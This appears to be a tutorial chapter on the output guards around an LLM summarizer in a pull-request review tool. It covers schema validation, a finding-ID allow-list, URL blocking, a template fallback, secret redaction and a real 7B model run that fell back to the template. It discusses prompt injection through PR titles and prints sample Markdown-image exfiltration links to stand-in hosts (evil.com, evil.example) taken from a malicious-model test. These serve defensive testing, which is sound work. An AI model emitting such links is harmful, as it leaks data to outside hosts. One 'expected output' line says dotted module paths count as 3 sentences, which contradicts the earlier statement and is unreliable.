# Part 24 — Synthesizer Guards, Deterministic Templates, Markdown Rendering, and Real-Model Honesty

In Part 23, Python code merged overlapping findings and computed the authoritative **`verdict`** and **`impact_score`**. Only at the very end (`src/prreview/synthesis/synthesizer.py` and `render.py` at commit `752b6d0`) does the pipeline translate those verified findings into readable prose and a final Markdown report.

This part explains every guard locking down the Synthesizer LLM, shows how `render.py` builds a deterministic, secret-free Markdown report, and shares an **honest real-model finding** from our 7B CPU run so you are ready for tough defense questions.

---

## 1. What the Synthesizer Does (and What It Is Forbidden From Doing)

### 1. In plain words + analogy
`synthesize_summary()` (`src/prreview/synthesis/synthesizer.py`, lines 176–242) makes **at most one logical LLM step** (`call_json` with `max_retries=1`), and **only** when:
- `findings` is non-empty (clean PRs take the **zero-token path** via `template_summary`),
- `use_llm=True` and `llm is not None`, and
- `BudgetGuard` is not already exceeded.

Look at what `_build_synth_user_prompt()` (`lines 147–173`) gives the LLM:
- Only the **top 8 ranked findings** (`MAX_SYNTH_FINDINGS = 8`), each with only `id`, `category`, `severity`, `path` (truncated to `200` chars, `<untrusted>`), and `explanation` (truncated to `300` chars, `<untrusted>`).
- Read-only code decisions: `"verdict_read_only"`, `"impact_score_read_only"`, `"severity_counts"`, and `"analysts"`.
- **Never sent:** `pr.title`, `pr.description`, raw file diffs, or source-code snippets!

And the model can return **only** two keys (`SynthesizerOutput`, `extra="forbid"`):
```json
{"summary": "3 to 5 sentences...", "before_merging": ["<= 5 action items"]}
```

**Analogy:** A press secretary summarizing a judge's written verdict. The press secretary is handed only the judge's 8 numbered bullet cards (`verdict_read_only` + finding IDs)—never the defendant's unverified letters (`pr.title`), and is forbidden from changing the sentence or inventing an 9th charge.

### 2. Why THIS project needs it
- **Invariant 2 & Invariant 4:** The Synthesizer may **never** invent new findings, reference nonexistent finding IDs, alter severities, or override `verdict`/`impact_score`.
- **Token budget (Invariant 5):** Sending top-8 compact summaries keeps prompts tiny (`~1–1.7K` total input tokens across a full review) so `qwen2.5-coder:7b` fits comfortably inside `num_ctx=4096`.

### 3. The real code (`src/prreview/synthesis/synthesizer.py`, lines 56–63, 147–173)
```python
 56: class SynthesizerOutput(BaseModel):
 57:     model_config = ConfigDict(extra="forbid")
 58:     summary: str
 59:     before_merging: list[str] = Field(default_factory=list, max_length=MAX_BEFORE_MERGING)
...
154:     compact = [
155:         {
156:             "id": f.id,
157:             "category": f.category,
158:             "severity": f.severity,
159:             "path": wrap_untrusted(f.location.path, max_chars=200),
160:             "explanation": wrap_untrusted(f.explanation or f.title, max_chars=300),
161:         }
162:         for f in findings[:MAX_SYNTH_FINDINGS]
163:     ]
```

### 4. Try it
```bash
git show 752b6d0:src/prreview/synthesis/synthesizer.py | sed -n '34,45p;147,174p'
```
Expected output: prints `SYNTHESIZER_SYSTEM` (with `DEFENCE_BLOCK`) and `_build_synth_user_prompt`, confirming neither `pr.title` nor `pr.description` nor raw snippets are included.

### 5. What would break if we removed it
Sending full raw diffs or letting `SynthesizerOutput` omit `extra="forbid"` would blow up CPU token latency, risk prompt injection via PR titles, and accept extra fabricated fields like `{"verdict": "approve"}` silently.

### 6. Honest weaknesses
- Notice in `synthesizer.py` lines `215–223`: `call_json` is called with default `params=None` (meaning temperature `0.0`), whereas `.agents/rules/05-llm-usage.md` mentions `"0-0.3 for the final prose"`. Keeping `0.0` trades prose variety for cache stability and determinism.

### 7. Defense line
*"The Synthesizer receives only top-8 compact finding cards plus read-only `verdict` and `impact_score` inside `<untrusted>` tags, outputting strictly `summary` and `before_merging` (`extra='forbid'`)."*

---

## 2. Code Guards, Retry Policy, and Malicious-`FakeLLM` Tests

### 1. In plain words + analogy
Inside `_make_scoped_synth_schema(valid_ids)` (`lines 65–106`), a Pydantic `@model_validator(mode="after")` enforces **five hard checks** on every LLM reply before accepting it:
1. **No URLs or Markdown links:** blocks `https://`, `http://`, and `](` in both `summary` and `before_merging` (stops Markdown image/link exfiltration attacks).
2. **Word caps:** trims via `sanitize_output_prose()` (`SUMMARY_MAX_WORDS = 120`, `BEFORE_ITEM_MAX_WORDS = 35`).
3. **Sentence count (`3` to `5`):** `count_sentences()` splits on `(?<=[.!?])\s+` so dotted module names like `myapp.services.orders` or numbers like `0.95` count as **1 sentence**, not 3!
4. **ID allow-list (`valid_ids`):** `_FINDING_ID_RE` finds every finding ID pattern mentioned in the text; if any ID is not in the top-8 `valid_ids` set, validation fails (`Unknown finding id(s) referenced`).
5. **1 retry then `template_summary()` fallback:** `call_json(..., max_retries=1)` sends the Pydantic validation error back once for self-correction; if the 2nd attempt also fails (or raises `LLMError` / `BudgetExceeded`), `synthesize_summary` logs a warning and returns deterministic `template_summary()`.

**Analogy:** An automated copy-editor guarding a newspaper printing press: if a reporter adds an unverified tracking link, invents a fake case number (`AR1_cycle:ffffffffffffffff`), or writes a 1-line stub instead of 3–5 sentences, it gets sent back once—and if still invalid, the press prints a safe standard boilerplate notice (`template_summary`).

### 2. Why THIS project needs it
- **Invariant 2 & Invariant 7:** Proves by unit test (`test_synthesizer_guards_malicious_fakellm_and_dotted_modules`, `tests/test_synthesis.py` lines 219–286) that even an intentionally **malicious `FakeLLM`** returning unknown IDs, exfiltration URLs (`https://evil.example/leak`), 1-sentence prose, or extra JSON keys (`"severity": "approve"`) cannot slip past code validation.

### 3. The real code (`src/prreview/synthesis/synthesizer.py`, lines 65–106, 232–242)
```python
 68:     class ScopedSynthesizerOutput(SynthesizerOutput):
 69:         @model_validator(mode="after")
 70:         def _validate_grounding_and_shape(self) -> ScopedSynthesizerOutput:
 71:             clean_summary = sanitize_output_prose(self.summary, SUMMARY_MAX_WORDS)
 72:             if "https://" in self.summary.lower() or "http://" in self.summary.lower() or "](" in self.summary:
 77:                 raise ValueError("URLs and markdown links are forbidden in summary")
 80:             sent_count = count_sentences(clean_summary)
 81:             if not (MIN_SUMMARY_SENTENCES <= sent_count <= MAX_SUMMARY_SENTENCES):
 82:                 raise ValueError(f"summary must contain 3 to 5 sentences, got {sent_count}")
...
 95:             mentioned_ids = set(_FINDING_ID_RE.findall(clean_summary))
 98:             unknown = sorted(mentioned_ids - valid_ids)
 99:             if unknown:
100:                 raise ValueError(f"Unknown finding id(s) referenced: {', '.join(unknown)}")
```

### 4. Try it
```bash
source ~/.venvs/prreview/bin/activate
pytest -q tests/test_synthesis.py::test_synthesizer_guards_malicious_fakellm_and_dotted_modules
```
Expected output: `1 passed`—proving dotted module paths count as 3 sentences, while unknown IDs, URLs, short summaries, and extra JSON fields are rejected and safely fall back to `template_summary`.

### 5. What would break if we removed it
Without `_make_scoped_synth_schema`, a hallucinating small LLM could invent convincing fake IDs (`SEC_sast:deadbeefdeadbeef`) or inject `![exfil](https://evil.com/?...)` links straight into the rendered PR comment.

### 6. Honest weaknesses
- `_FINDING_ID_RE` validates exact ID strings matching `CAT:16-hex`; if a model invents a fake *prose* claim without an ID token (e.g., *"also check module foo.py"*), the regex allows it inside the 120-word summary (mitigated because the deterministic findings table below remains ground truth!).

### 7. Defense line
*"`_make_scoped_synth_schema` validates every generated summary against an allow-list of input finding IDs, blocks URLs/links, enforces 3–5 sentences (without breaking on dotted module names), and retries at most once before falling back to `template_summary()`."*

---

## 3. Deterministic Template & Safe Markdown Renderer (`render.py`)

### 1. In plain words + analogy
Whether `template_summary()` runs (zero-finding PR, `--no-llm`, budget exhaustion, or 2-strike validation fallback) or the LLM summary passes validation, **`render_markdown()`** (`src/prreview/synthesis/render.py`, lines 63–137) assembles the final human-readable Markdown report purely in Python:
1. **Header:** `# PR Review: <VERDICT> (Impact <score>/100)`, repo name, `base..head` short SHAs, finding count.
2. **`## Summary`:** runs `redact_secrets(final.summary)`.
3. **`## Findings` table:** numbered rows with `Severity | Type | ID | Location | Evidence`. Crucially, `format_evidence_line()` (`lines 15–60`) renders **structured JSON facts** (like `cycle: a -> b -> a`, `ccn=2->20 (+18)`, `pattern=aws_access_key redacted=AKIA**** sha256=1a5d44a2dca1`)—**never** raw source snippets and **never** raw secret literals!
4. **`## Before Merging`:** uses LLM action bullets if provided, else deterministic medium/high/critical finding bullets, with `redact_secrets()` applied to every line.
5. **`## Notices` & `## Run Metadata`:** prints all sorted analyst statuses (`debt=ok, dependency=ok, security=ok`), tokens, LLM calls, elapsed seconds, and cost.

**Analogy:** A bank statement template. Even if a clerk writes the short cover note at the top (`## Summary`), the actual transaction table (`## Findings`) is printed directly from verified ledger records (`Evidence`), and an ink stamp (`redact_secrets`) automatically blacks out any accidental account number anywhere on the page.

### 2. Why THIS project needs it
- **Security & Reproducibility:** Guaranteed identical Markdown across `--no-llm` runs, safe table escaping (`|` → `\|`), and defense-in-depth secret redaction across every output section (`test_render_markdown_includes_ids_notices_and_redacts_secrets`).

### 3. The real code (`src/prreview/synthesis/render.py`, lines 11–12, 55–59, 71–80)
```python
 11: def _escape_cell(text: str) -> str:
 12:     return redact_secrets(text).replace("|", "\\|").replace("\n", " ").strip()
...
 55:     if cat == "SEC_secret":
 56:         return _escape_cell(
 57:             f"pattern={data.get('pattern', '?')} redacted={data.get('redacted', '****')} "
 58:             f"sha256={data.get('sha256_prefix', '')}"
 59:         )
```

### 4. Try it
```bash
source ~/.venvs/prreview/bin/activate
pytest -q tests/test_synthesis.py::test_render_markdown_includes_ids_notices_and_redacts_secrets
```
Expected output: `1 passed`—verifies `# PR Review: BLOCK (Impact 42/100)`, finding ID presence, notice inclusion, and full removal of the synthetic AWS key literal via `[REDACTED]`.

### 5. What would break if we removed it
Printing `raw` Semgrep snippets or unredacted LLM text directly into `report.md` could leak an accidentally echoed API key or break Markdown tables on pipe characters (`|`).

### 6. Honest weaknesses
- `format_evidence_line` displays only `finding.evidence[0]` in the table column—compact for Markdown readability, while full multi-evidence details (such as `merge` cluster members or `llm` triage notes) live in `final.json`.

### 7. Defense line
*"`render_markdown` builds the findings table strictly from deterministic `Evidence` JSON—never raw code snippets—and applies `redact_secrets()` across every prose line as a final defense-in-depth gate."*

---

## 4. Honest Real-Model Observation (`752b6d0`) & What It Means at the Defense

Here is a crucial **honest result** recorded during Phase 4 testing with real `qwen2.5-coder:7b` on CPU (`regress/sec-sql-injection`, `--mode none`):
- Total runtime: **`222.6s`**, **`verdict = request_changes`**, **`impact = 35`**, **`tokens_in = 1699`**, **`tokens_out = 204`**.
- Look at the counts: **`llm_calls = 3`** (`1` triage call inside `enrich` + **`2` synthesizer calls** inside `synthesize`!), and the generated `## Summary` was **word-for-word identical to `template_summary()`**!

**What happened?**
1. In `enrich`, triage used **1** LLM call (`SEC_sast`).
2. In `synthesize`, `call_json(..., max_retries=1)` called `qwen2.5-coder:7b` (`call #2`), one of our strict schema guards rejected the output (wrong sentence count, missing/invalid ID, URL, or extra JSON field), so `call_json` retried once (`call #3`)—and when the 2nd attempt also failed validation, `synthesize_summary` cleanly caught `ValidationError` and used **`template_summary()`**!
3. The exact rejection reason on the 7B run is being diagnosed in **Phase 5**—so at `752b6d0`, **do NOT claim 7B LLM prose synthesis is a finished feature**!

**Why this actually proves our architecture works for your live demo:**
Notice `verdict` (`request_changes`), `impact_score` (`35`), `findings`, `evidence`, and `report.md` were **100% unaffected**! Even when the local 7B model stalls or fails formatting guards twice, the system never crashes, never hallucinates fake findings, and produces a complete, valid report.

---

## How to Answer the Professor: *"Where does the LLM add value, then?"* (60-Second Answer)

> *"Professor, in this architecture the LLM never detects bugs, computes metrics, or chooses verdicts—all of that belongs to deterministic tools (`tree-sitter`, `networkx`, `lizard`, `Semgrep`, regex/entropy) and Python scoring code.*
>
> *The LLM has three strictly bounded jobs, all running host-side on compact inputs: first, **explaining** cryptic dependency cycles and layer violations in plain developer language (`explain.py`); second, **triaging** static Semgrep alerts inside a 30-line code window to filter false positives (`triage.py`, downgrade-only); and third, **synthesizing** up to 8 findings into a 3–5 sentence executive overview (`synthesizer.py`).*
>
> *Every LLM output passes strict Pydantic guards (`extra='forbid'`, ID allow-lists, no links). If our small local 7B model fails validation—as we honestly observed in our Phase 4 `sec-sql-injection` run (`llm_calls=3`, triggering `template_summary` fallback)—the deterministic template takes over so safety, accuracy, and verdicts never degrade."*

---

## Check Questions (Answers at the bottom)

1. Why does `_build_synth_user_prompt` omit `pr.title`, `pr.description`, and raw code snippets, and pass `verdict_read_only` + `impact_score_read_only` instead?
2. Why does `count_sentences()` split on `(?<=[.!?])\s+` rather than splitting on every `.` character?
3. On our real `qwen2.5-coder:7b` run of `regress/sec-sql-injection`, `llm_calls` was `3` and `summary` matched `template_summary()`. Explain step by step which node made call `#1` vs calls `#2` and `#3`, and why the final verdict (`request_changes`) and impact (`35`) stayed intact.

---

<details>
<summary>Answers to Check Questions (try answering before opening!)</summary>

1. Omitting `pr.title` and `pr.description` blocks an obvious indirect prompt-injection channel, and sending compact top-8 summaries keeps tokens small (`num_ctx=4096`). Passing `verdict_read_only` and `impact_score_read_only` lets the model describe the true code-owned outcome without ever choosing or altering it (Invariant 4).
2. Python module paths (`myapp.services.orders`) and decimal confidences (`0.95`) contain periods without trailing whitespace. Splitting only on punctuation followed by whitespace (`\s+`) prevents dotted identifiers from breaking the strict `3 <= sent_count <= 5` guard.
3. Call **`#1`** came from `enrich` running `triage_security_findings` on the single `SEC_sast` finding. Calls **`#2` and `#3`** came from `synthesize_summary`'s `call_json(..., max_retries=1)`: our strict schema rejected the 7B model's first JSON response, triggered 1 retry (`#3`), rejected that too, and caught `ValidationError` to return `template_summary()`. Because `score_and_verdict` already computed `request_changes` and `35` in deterministic code before synthesis ran, those values were completely unaffected.

</details>
